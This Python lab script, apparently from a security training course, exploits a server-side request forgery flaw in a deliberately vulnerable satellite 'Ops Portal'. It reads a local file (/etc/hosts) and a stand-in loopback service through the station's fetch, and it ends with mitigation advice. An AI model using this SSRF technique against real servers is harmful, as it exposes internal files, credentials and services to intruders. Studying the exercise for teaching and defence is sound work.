#!/usr/bin/env python3
"""Exercise 17: the tracker fetches its orbital elements from any location
the operator types, server-side.

Lab exercise against your own PWNSAT-C3 Ops Portal on loopback.

backend/ops_portal/tracking.py, track(): the `source` parameter is handed to
urllib with no allow-list and no scheme check. urllib speaks file:// as
happily as https://, and the fetch happens from the station, which sits
somewhere the operator's browser does not.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import http.server
import re
import threading
import urllib.parse
import urllib.request

LAB_DEFAULT = "http://127.0.0.1:8000"

# Stands in for something that listens on the station's loopback and is not
# meant to be reachable from outside it -- a metadata service, an admin
# socket, the rotator controller's API.
INTERNAL_BANNER = b"internal-service: rotator controller, token ROT-7781-LAB\n"


class InternalService(http.server.BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802 - http.server's interface
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(INTERNAL_BANNER)))
        self.end_headers()
        self.wfile.write(INTERNAL_BANNER)

    def log_message(self, *args):
        pass


def sign_in(target: str, user: str, password: str):
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": user, "password": password}).encode()
    client.open(f"{target}/ops/login", form, timeout=10).read()
    return client


def fetch_as_station(client, target: str, source: str) -> str:
    query = urllib.parse.urlencode({"source": source})
    with client.open(f"{target}/ops/track?{query}", timeout=15) as response:
        body = response.read().decode("utf-8", "replace")
    blocks = re.findall(r"<pre>(.*?)</pre>", body, re.S)
    if blocks:
        return html.unescape(blocks[-1]).strip()
    error = re.search(r'class="panel bad">(.*?)</div>', body, re.S)
    return "!" + html.unescape(re.sub(r"<[^>]+>", "", error.group(1))).strip() if error else ""


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT)
    parser.add_argument("--user", default="operator")
    parser.add_argument("--password", default="pwnsat")
    parser.add_argument("--file", default="/etc/hosts",
                        help="local file to read through the station (default /etc/hosts)")
    parser.add_argument("--internal", type=int, default=8098,
                        help="loopback port for the stand-in internal service")
    args = parser.parse_args()

    client = sign_in(args.target, args.user, args.password)
    print(f"[*] signed in as {args.user}")

    print("[*] what the field is for: an element set over https")
    out = fetch_as_station(client, args.target,
                           "https://celestrak.org/NORAD/elements/gp.php?GROUP=stations&FORMAT=tle")
    first = out.splitlines()[0] if out and not out.startswith("!") else out
    print(f"    {first[:70]}")

    print(f"[*] same field, local scheme: file://{args.file}")
    out = fetch_as_station(client, args.target, f"file://{args.file}")
    if out.startswith("!") or not out:
        print(f"    [-] refused: {out[1:80]}")
        return 1
    print("[+] the station read a local file and handed it back:")
    for line in out.splitlines()[:4]:
        print(f"    {line}")

    httpd = http.server.HTTPServer(("127.0.0.1", args.internal), InternalService)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    internal = f"http://127.0.0.1:{args.internal}/"
    print(f"[*] same field, a loopback-only service at {internal}")
    out = fetch_as_station(client, args.target, internal)
    httpd.shutdown()
    if out.startswith("!") or not out:
        print(f"    [-] refused: {out[1:80]}")
    else:
        print(f"[+] the station fetched it for us: {out.strip()}")

    print()
    print("[*] note: pointing the field at the station itself hangs instead of")
    print("    answering. The fetch is a blocking call inside an async route,")
    print("    so it holds the event loop and the station cannot serve its own")
    print("    request. A denial of service hiding inside the SSRF.")

    print()
    print("[*] mitigation: keep a fixed list of element sources; allow only")
    print("    https; resolve the host and refuse private, loopback and")
    print("    link-local addresses; and fetch on a schedule from the server")
    print("    rather than on a user's request.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
